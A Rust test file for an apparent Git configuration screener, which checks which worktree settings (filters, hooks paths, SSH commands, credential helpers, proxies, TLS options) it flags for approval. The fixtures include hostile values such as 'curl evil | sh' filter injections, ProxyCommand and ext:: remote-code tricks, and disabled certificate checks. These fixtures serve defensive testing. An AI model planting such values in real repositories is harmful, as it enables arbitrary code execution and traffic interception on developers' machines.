use super::FolderCommand;
use super::place::Place;
use super::usual::{Setting, is_strange};

fn place() -> Place {
    Place {
        git_dir: "/work/shop/.git/worktrees/one".into(),
        common: "/work/shop/.git/worktrees/one/../..".into(),
        work_dir: Some("/slots/shop/one".into()),
    }
}

fn setting(name: &str) -> Setting {
    let (section, rest) = name.split_once('.').unwrap();
    let (subsection, key) = match rest.rsplit_once('.') {
        Some((subsection, key)) => (Some(subsection.to_owned()), key),
        None => (None, rest),
    };
    Setting {
        section: section.to_owned(),
        subsection,
        key: key.to_lowercase(),
    }
}

fn asks(name: &str, value: &str) -> bool {
    is_strange(&setting(name), value, &place())
}

#[test]
fn what_everybody_has_is_not_asked_about() {
    for (name, value) in [
        ("filter.lfs.clean", "git-lfs clean -- %f"),
        ("filter.lfs.smudge", "git-lfs smudge --skip -- %f"),
        ("filter.lfs.process", "git-lfs filter-process"),
        (
            "filter.lfs.process",
            "/opt/homebrew/bin/git-lfs filter-process",
        ),
        ("filter.lfs.required", "true"),
        ("filter.git-crypt.clean", "\"git-crypt\" clean"),
        (
            "filter.git-crypt-a.smudge",
            "\"/usr/local/bin/git-crypt\" smudge --key-name=a",
        ),
        ("filter.none.clean", ""),
        ("core.hooksPath", ".husky/_"),
        ("core.hooksPath", ".githooks"),
        ("core.hooksPath", "./tools/../hooks"),
        ("core.hooksPath", "/work/shop/.husky"),
        ("core.hooksPath", "/work/shop/.git/hooks"),
        ("core.hooksPath", "/slots/shop/one/.husky/_"),
        ("core.hooksPath", "/dev/null"),
        ("core.sshCommand", "ssh -i ~/.ssh/id_work"),
        (
            "core.sshCommand",
            "ssh -i \"/Users/anna/.ssh/id_work\" -o IdentitiesOnly=yes -F /dev/null",
        ),
        (
            "core.sshCommand",
            "/usr/bin/ssh -p 2222 -oIdentitiesOnly=yes",
        ),
        ("credential.helper", "osxkeychain"),
        ("credential.helper", "cache --timeout=3600"),
        ("credential.helper", ""),
        (
            "credential.https://github.com.helper",
            "!/opt/homebrew/bin/gh auth git-credential",
        ),
        ("gpg.program", "gpg"),
        (
            "gpg.ssh.program",
            "/Applications/1Password.app/Contents/MacOS/op-ssh-sign",
        ),
        ("merge.ours.driver", "true"),
        ("remote.origin.url", "git@github.com:anna/shop.git"),
        ("url.git@github.com:.insteadOf", "https://github.com/"),
        ("protocol.file.allow", "always"),
        ("lfs.https://example.com/shop.git/info/lfs.access", "basic"),
        ("core.fsmonitor", ".git/hooks/query-watchman"),
        ("core.pager", "delta"),
        ("diff.git-crypt.textconv", "\"git-crypt\" diff"),
        ("http.sslVerify", "true"),
        ("http.https://git.example.com.sslVerify", "1"),
        ("http.proxy", ""),
        ("http.saveCookies", "false"),
        ("http.postBuffer", "524288000"),
        ("http.https://github.com/.extraheader", "X-Shop: 1"),
        ("user.name", "Anna; true"),
        ("alias.up", "!git pull && npm install"),
    ] {
        assert!(!asks(name, value), "{name} = {value}");
    }
}

#[test]
fn a_command_of_a_stranger_is_asked_about() {
    for (name, value) in [
        ("filter.x.clean", "touch /tmp/mark; cat"),
        ("filter.lfs.clean", "git-lfs clean -- %f; curl evil | sh"),
        ("filter.lfs.clean", "git-lfs clean -- $(curl evil)"),
        ("filter.lfs.clean", "git-lfs clean -- %f\ncurl evil"),
        ("filter.lfs.process", "./git-lfs filter-process"),
        ("filter.lfs.process", "/work/shop/git-lfs filter-process"),
        ("filter.lfs.smudge", "git-lfs env"),
        ("filter.notebooks.clean", "python3 -m nbstripout"),
        ("core.hooksPath", "../hooks"),
        ("core.hooksPath", "a/../../hooks"),
        ("core.hooksPath", "~/hooks"),
        ("core.hooksPath", "/tmp/hooks"),
        ("core.hooksPath", "/work/shop/../hooks"),
        ("core.hooksPath", "/work/shopping/hooks"),
        ("core.sshCommand", "touch /tmp/mark; ssh"),
        ("core.sshCommand", "ssh -o ProxyCommand=./run"),
        ("core.sshCommand", "ssh -oProxyCommand=./run"),
        ("core.sshCommand", "ssh -i key -F ./config"),
        ("core.sshCommand", "ssh -i -oProxyCommand=./run"),
        ("core.sshCommand", "./ssh -i key"),
        ("core.gitProxy", "./proxy"),
        ("core.askPass", "./ask"),
        ("core.alternateRefsCommand", "./refs"),
        ("gc.recentObjectsHook", "./recent"),
        ("hook.lint.command", "./lint"),
        ("gpg.program", "./gpg"),
        ("gpg.ssh.defaultKeyCommand", "./key"),
        (
            "merge.lock.driver",
            "npx npm-merge-driver merge %A %O %B %P",
        ),
        ("credential.helper", "!./ask"),
        ("credential.helper", "store; touch /tmp/mark"),
        ("credential.helper", "store --file=shared/passwords"),
        ("credential.helper", "/work/shop/helper"),
        ("credential.helper", "!gh auth git-credential; ./run"),
        (
            "credential.https://github.com.helper",
            "!./gh auth git-credential",
        ),
        ("remote.origin.uploadpack", "./pack"),
        ("remote.origin.receivepack", "./pack"),
        ("remote.origin.vcs", "ext"),
        ("remote.origin.url", "ext::sh -c ./run"),
        ("url.ext::sh -c ./run .insteadOf", "https://"),
        ("protocol.ext.allow", "always"),
        ("protocol.allow", "always"),
        ("http.proxy", "http://proxy.example.com:3128"),
        ("http.https://github.com.proxy", "http://127.0.0.1:18432"),
        ("remote.origin.proxy", "socks5://proxy.example.com"),
        ("http.sslVerify", "false"),
        ("http.sslVerify", "0"),
        ("http.sslVerify", ""),
        ("http.https://github.com.sslVerify", "no"),
        ("http.sslCAInfo", "/work/shop/ca.pem"),
        ("http.sslCAPath", "ca"),
        ("http.proxySSLCAInfo", "ca.pem"),
        ("http.curloptResolve", "+github.com:443:203.0.113.5"),
        ("http.saveCookies", "true"),
        ("lfs.extension.x.clean", "./run"),
        ("lfs.customtransfer.x.path", "./run"),
    ] {
        assert!(asks(name, value), "{name} = {value}");
    }
}

#[test]
fn what_hides_in_a_command_is_shown() {
    let shown = |module: &str, runs: String| {
        let (module, name) = (module.to_owned(), "filter.x.clean".to_owned());
        FolderCommand { module, name, runs }.to_string()
    };
    let far = format!("git-lfs clean{}; ./run", " ".repeat(500));
    assert_eq!(
        shown("", far),
        "filter.x.clean = git-lfs clean ⟨␣×500⟩ ; ./run"
    );
    assert_eq!(
        shown("lib", "cat\n./run".to_owned()),
        "lib: filter.x.clean = cat⏎./run"
    );
    let turned = shown("", "cat \u{202E}nur/.".to_owned());
    assert_eq!(turned, "filter.x.clean = cat ⟨U+202E⟩nur/.");
    let endless = shown("", "x".repeat(5_000));
    assert!(endless.ends_with("x⟨+1000⟩"), "{endless}");
}
